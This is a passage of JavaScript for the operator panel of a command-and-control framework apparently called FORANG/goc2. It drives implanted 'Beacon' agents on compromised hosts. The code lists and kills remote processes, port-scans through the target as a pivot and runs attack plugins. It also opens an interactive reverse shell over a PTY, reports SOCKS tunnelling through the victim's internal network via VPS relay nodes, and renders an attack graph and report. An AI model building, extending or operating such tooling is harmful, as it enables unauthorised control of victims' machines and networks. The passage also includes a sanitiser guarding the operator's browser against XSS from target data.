      const d = await r.json().catch(() => ({}));
      toast(d.error || "Backup failed", "error");
      return;
    }
    const blob = await r.blob();
    const cd = r.headers.get("Content-Disposition") || "";
    const m = /filename\*?=(?:UTF-8'')?"?([^\";]+)"?/i.exec(cd);
    const name = m ? decodeURIComponent(m[1]) : "c2-backup.zip";
    const a = document.createElement("a");
    const url = URL.createObjectURL(blob);
    a.href = url;
    a.download = name;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
    toast("Backup download started (it contains keys — store it safely)", "success");
  } catch (e) {
    toast("Backup failed: " + e, "error");
  } finally {
    if (btn) btn.disabled = false;
  }
}


/* ═════════ FORANG feature panels: processes / network / plugins / attack graph ═════════ */

function _agentOrToast() {
  if (!S.selectedAgent) { toast("Select an Agent on the left first", "error"); return null; }
  return S.selectedAgent.id;
}

async function _capi(path, opts) {
  const r = await fetch(path, opts);
  const d = await r.json().catch(() => ({}));
  if (!r.ok) { toast(d.error || ("HTTP " + r.status), "error"); return null; }
  return d;
}

// ── Processes ──
async function procRefresh() {
  const aid = _agentOrToast(); if (!aid) return;
  const tbody = document.getElementById("proc-tbody");
  tbody.innerHTML = '<tr><td colspan="4" style="padding:16px;text-align:center;opacity:.55">Command issued; waiting for the Beacon to report back (about 3–10s)…</td></tr>';
  const d = await _capi(`/api/proc?agent_id=${encodeURIComponent(aid)}`);
  if (!d) return;
  if (!d.procs?.length) {
    tbody.innerHTML = '<tr><td colspan="4" style="padding:16px;text-align:center;opacity:.55">No process data</td></tr>';
    return;
  }
  tbody.innerHTML = d.procs.map(p => `
    <tr style="border-top:1px solid var(--border)">
      <td style="padding:4px 12px;font-family:var(--mono)">${esc(p.pid)}</td>
      <td style="padding:4px 12px;font-family:var(--mono);max-width:520px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="${esc(p.name || p.cmd || "")}">${esc(p.name || p.cmd || "")}</td>
      <td style="padding:4px 12px;opacity:.7;font-family:var(--mono)">${esc(p.mem || "")}</td>
      <td><button class="btn-sm btn-danger" onclick="procKill('${esc(p.pid)}')">Kill</button></td>
    </tr>`).join("");
}

async function procKill(pid) {
  const aid = _agentOrToast(); if (!aid) return;
  if (!confirm(`Kill process ${pid}?`)) return;
  const d = await _capi("/api/proc/kill", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: aid, pid }),
  });
  if (d) { toast(d.output || "done", "info"); setTimeout(procRefresh, 1500); }
}

// ── Network probe ──
async function netScan() {
  const aid = _agentOrToast(); if (!aid) return;
  const host = document.getElementById("net-host").value.trim() || "127.0.0.1";
  const ports = document.getElementById("net-ports").value.split(",").map(x => parseInt(x.trim())).filter(n => n > 0 && n < 65536);
  if (!ports.length) { toast("The port list is empty", "error"); return; }
  const out = document.getElementById("net-out");
  out.textContent = `[*] Scanning ${host} (${ports.length} ports, using the target as a pivot)…`;
  const d = await _capi("/api/net/scan", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: aid, host, ports }),
  });
  out.textContent = d ? (d.output || "(no output)") : "[!] Scan failed";
}

async function netNetstat() {
  const aid = _agentOrToast(); if (!aid) return;
  const out = document.getElementById("net-out");
  out.textContent = "[*] Fetching…";
  const d = await _capi("/api/net/netstat", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: aid }),
  });
  out.textContent = d ? (d.output || "(no output)") : "[!] Failed";
}

// ── Plugins ──
async function pluginsRefresh() {
  const list = document.getElementById("plugin-list");
  const d = await _capi("/api/plugins");
  if (!d) return;
  if (!d.plugins?.length) {
    list.innerHTML = '<div style="opacity:.55;padding:12px">No plugins</div>';
    return;
  }
  list.innerHTML = d.plugins.map(pl => `
    <div style="display:flex;align-items:center;gap:12px;padding:10px 14px;background:var(--bg-2);border:1px solid var(--border);border-radius:6px">
      <div style="flex:1;min-width:0">
        <div style="font-weight:600">${esc(pl.name)} ${pl.builtin ? '<span class="agent-chip">built-in</span>' : ""}</div>
        <div style="font-size:11px;opacity:.65">${esc(pl.description || "")}</div>
      </div>
      <button class="btn-primary" style="padding:5px 14px" onclick="pluginRun(${pl.id}, '${esc(pl.name)}')">▶ Run</button>
    </div>`).join("");
}

async function pluginRun(id, name) {
  const aid = _agentOrToast(); if (!aid) return;
  const out = document.getElementById("plugin-out");
  out.style.display = "block";
  out.textContent = `[*] Running plugin "${name}"…`;
  const d = await _capi("/api/plugins/run", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: aid, plugin_id: id }),
  });
  if (!d) return;
  const ok = (d.steps || []).filter(s => !s.error).length;
  out.textContent = `"${d.plugin}" ${ok}/${(d.steps || []).length} steps succeeded\n\n` +
    (d.steps || []).map(s => `$ ${s.cmd}  (${s.ms}ms)\n${s.error ? "[!] " + s.error : (s.output || "").slice(0, 3000)}\n`).join("\n");
}

// ── Attack graph ──
async function graphRefresh() {
  const aid = _agentOrToast(); if (!aid) return;
  const list = document.getElementById("graph-list");
  const d = await _capi(`/api/graph?agent_id=${encodeURIComponent(aid)}`);
  if (!d) return;
  if (!d.nodes?.length) {
    list.innerHTML = '<div style="opacity:.55;padding:12px">Graph is empty — commands, plugins and collection actions are added automatically</div>';
    return;
  }
  const typeColor = { beacon: "#8b949e", action: "#58a6ff", plugin: "#d2a8ff", collect: "#3fb950", schedule: "#d29922" };
  const typeLabel = { beacon: "session", action: "action", plugin: "plugin", collect: "collection", schedule: "schedule" };
  list.innerHTML = d.nodes.map(n => `
    <div style="display:flex;gap:12px;padding:10px 14px;background:var(--bg-2);border:1px solid var(--border);border-radius:6px">
      <span style="flex-shrink:0;font-size:10px;font-weight:700;color:#fff;background:${typeColor[n.type] || "#888"};border-radius:4px;padding:2px 8px;height:fit-content">${esc(typeLabel[n.type] || n.type)}</span>
      <div style="flex:1;min-width:0">
        <div style="font-size:12px;font-weight:600">${esc(n.label)} ${n.status === "failed" ? '<span style="color:#f85149">✗</span>' : ""}</div>
        ${n.detail ? `<pre style="margin:4px 0 0;font-size:10px;opacity:.6;white-space:pre-wrap;max-height:120px;overflow:auto;font-family:var(--mono)">${esc(n.detail.slice(0, 800))}</pre>` : ""}
      </div>
      <span style="flex-shrink:0;font-size:10px;opacity:.5">${esc(n.at || "")}</span>
    </div>`).join("");
}


/* ═══ Security: DOM-level HTML sanitisation (audit fix)
 * marked.parse does not sanitise HTML — report content aggregates beacon echoes and audit details (target-controlled),
 * and feeding it to innerHTML unsanitised is target → operator-browser stored XSS (stealing the localStorage token).
 * Rules: drop dangerous elements wholesale, on* event attributes, and javascript:/vbscript:/non-image data: URLs. */
function sanitizeHTML(html) {
  const tpl = document.createElement("template");
  tpl.innerHTML = String(html || "");
  const BAD_TAGS = new Set(["script","iframe","object","embed","link","meta","base","style","form","input","button","textarea","select"]);
  const walk = (root) => {
    for (const el of [...root.querySelectorAll("*")]) {
      if (BAD_TAGS.has(el.tagName.toLowerCase())) { el.remove(); continue; }
      for (const attr of [...el.attributes]) {
        const n = attr.name.toLowerCase();
        if (n.startsWith("on")) { el.removeAttribute(attr.name); continue; }
        if (n === "href" || n === "src" || n === "xlink:href" || n === "action") {
          const v = (attr.value || "").trim().toLowerCase();
          if (v.startsWith("javascript:") || v.startsWith("vbscript:") ||
              (v.startsWith("data:") && !/^data:image\/(png|gif|jpeg|jpg|webp|svg)/.test(v))) {
            el.removeAttribute(attr.name);
          }
        }
      }
    }
  };
  walk(tpl.content);
  return tpl.innerHTML;
}

/* ═════════ Second-stage port: reverse shell (goc2 PTY xterm) / tunnel / report ═════════ */

const PTY = { term: null, fit: null, sid: null, agent: null, cursor: 0, timer: null, alive: false };

async function ptyConnect() {
  if (!S.selectedAgent) { toast("Select an Agent first", "error"); return; }
  if (PTY.term) { toast("Connected", "info"); return; }
  // Load xterm dynamically (vendored already)
  if (!window.Terminal) {
    await new Promise((res, rej) => {
      const l = document.createElement("link"); l.rel = "stylesheet";
      l.href = "static/vendor/xterm/xterm.css"; document.head.appendChild(l);
      const s = document.createElement("script");
      s.src = "static/vendor/xterm/xterm.js"; s.onload = res; s.onerror = rej;
      document.head.appendChild(s);
    }).catch(() => { toast("Failed to load xterm", "error"); return; });
  }
  const term = new Terminal({ fontSize: 12, theme: { background: "#0d1117" }, cursorBlink: true });
  const mount = document.getElementById("pty-term");
  mount.innerHTML = "";
  term.open(mount);
  PTY.term = term; PTY.agent = S.selectedAgent.id; PTY.cursor = 0; PTY.alive = true;

  const d = await _capi("/api/wsshell/attach", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ agent_id: PTY.agent, cols: Math.floor(mount.clientWidth / 8.4), rows: Math.floor(mount.clientHeight / 17) }),
  });
  if (!d || !d.session_id) { ptyCleanup(); toast("PTY attach failed", "error"); return; }
  PTY.sid = d.session_id;
  document.getElementById("wsshell-status").textContent = d.spawn_to || "connected";
  document.getElementById("wsshell-status").className = "agent-chip chip-online";
  toast("Shell connected (" + (d.spawn_to || "") + "）", "success");

  // attach is asynchronous (the beacon needs 1-2 heartbeats) — enable input only once the first output arrives,
  // otherwise anything typed early lands in a session that is not ready
  PTY.ready = false;
  const _origPoll = ptyPoll;
  ptyPoll = async function() {
    await _origPoll();
    if (!PTY.ready && PTY.term && PTY.term.buffer.active.length > 1) {
      PTY.ready = true;
      PTY.term.write("\r\n[session ready, commands accepted]\r\n");
    }
  };
  term.onData(data => {
    if (!PTY.ready) return;
    const b64 = btoa(String.fromCharCode(...new TextEncoder().encode(data)));
    _capi("/api/wsshell/input", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ agent_id: PTY.agent, sid: PTY.sid, data: b64 }),
    });
  });

  PTY.timer = setInterval(ptyPoll, 350);
}

async function ptyPoll() {
  if (!PTY.sid || !PTY.term) return;
  const d = await _capi(`/api/wsshell/stream?agent_id=${PTY.agent}&sid=${PTY.sid}&cursor=${PTY.cursor}`);
  if (!d) return;
  if (d.data) {
    const bin = atob(d.data);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    PTY.term.write(new TextDecoder("utf-8", { fatal: false }).decode(bytes));
  }
  PTY.cursor = d.cursor || PTY.cursor;
  if (d.alive === false) {
    PTY.term.write("\r\n[session ended]\r\n");
    ptyDisconnect(true);
  }
}

async function ptyDisconnect(silent) {
  if (PTY.sid) {
    await _capi("/api/wsshell/close", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ agent_id: PTY.agent, sid: PTY.sid }),
    });
  }
  ptyCleanup();
  if (!silent) toast("Shell disconnected", "info");
}

function ptyCleanup() {
  if (PTY.timer) clearInterval(PTY.timer);
  PTY.timer = null; PTY.sid = null; PTY.term = null; PTY.cursor = 0;
  const st = document.getElementById("wsshell-status");
  if (st) { st.textContent = "Disconnected"; st.className = "agent-chip chip-offline"; }
}

// ── Tunnel (goc2 socks + forwarders) ──
async function tunnelLoad() {
  const out = document.getElementById("tunnel-out");
  if (!out) return;
  out.textContent = "[*] Loading…";
  const d = await _capi("/api/tunnel/status");
  if (!d) return;
  let md = "## SOCKS tunnel\n\n";
  const sk = d.socks || {};
  md += sk.running ? `- Status: **running** \`${sk.addr}\`\n- Active beacons: ${sk.active_beacons}\n- Usage: \`curl --socks5-hostname <server>${sk.addr} TARGET_URL\` (egresses through the target's internal network)\n`
                   : "- Status: not enabled (the goc2 server needs the -socks flag)\n";
  md += "\n## Forwarders (VPS traffic relay nodes)\n\n";
  const fw = d.forwarders || [];
  if (!fw.length) md += "(none yet)\n";
  else {
    md += "| Name | VPS | Status |\n|---|---|---|\n";
    fw.forEach(f => md += `| ${f.name} | ${f.vps_host}:${f.vps_port} | ${f.status || "-"} |\n`);
  }
  out.textContent = md;
}

// ── Report (markdown rendering + download) ──
async function p2ReportLoad() {
  if (!S.selectedAgent) { toast("Select an Agent first", "error"); return; }
  const el = document.getElementById("report-content");
  el.innerHTML = '<div style="color:var(--text-muted);padding:20px">Generating…</div>';
  const d = await _capi(`/api/report/${S.selectedAgent.id}`);
  if (!d) return;
  el.innerHTML = sanitizeHTML(window.marked ? marked.parse(d.report || "") : `<pre>${esc(d.report || "")}</pre>`);
}

// Overrides the original report download (which went through Flask fmt=md)
async function reportDownload() {
  if (!S.selectedAgent) return;
  const d = await _capi(`/api/report/${S.selectedAgent.id}`);
  if (!d) return;
  const blob = new Blob([d.report || ""], { type: "text/markdown" });
  const a = document.createElement("a");
  a.href = URL.createObjectURL(blob);
  a.download = `c2-report-${S.selectedAgent.hostname || "agent"}.md`;
  a.click();
}


/* ═══ Report panel takeover: the original loadReport/downloadReport followed the Flask contract (/api/report JSON
 * structure parsed by renderReport), while the FORANG adapter returns {report: markdown} — overridden by name,
 * so the panel buttons, search and download all go through markdown rendering. */
loadReport = p2ReportLoad;
downloadReport = function(ev) { if (ev) ev.preventDefault(); reportDownload(); };
reportSearch = function(q) {
  q = (q || '').trim().toLowerCase();
  const el = document.getElementById('report-content');
  if (!el) return;
  let n = 0;
  el.querySelectorAll('li,pre,code,td,p,h1,h2,h3').forEach(node => {
    const hit = !q || (node.textContent || '').toLowerCase().includes(q);
    node.style.background = (hit && q) ? 'rgba(88,166,255,.18)' : '';
    if (hit && q) n++;
  });
  const sc = document.getElementById('report-search-count');
  if (sc) sc.textContent = q ? String(n) : '';
};
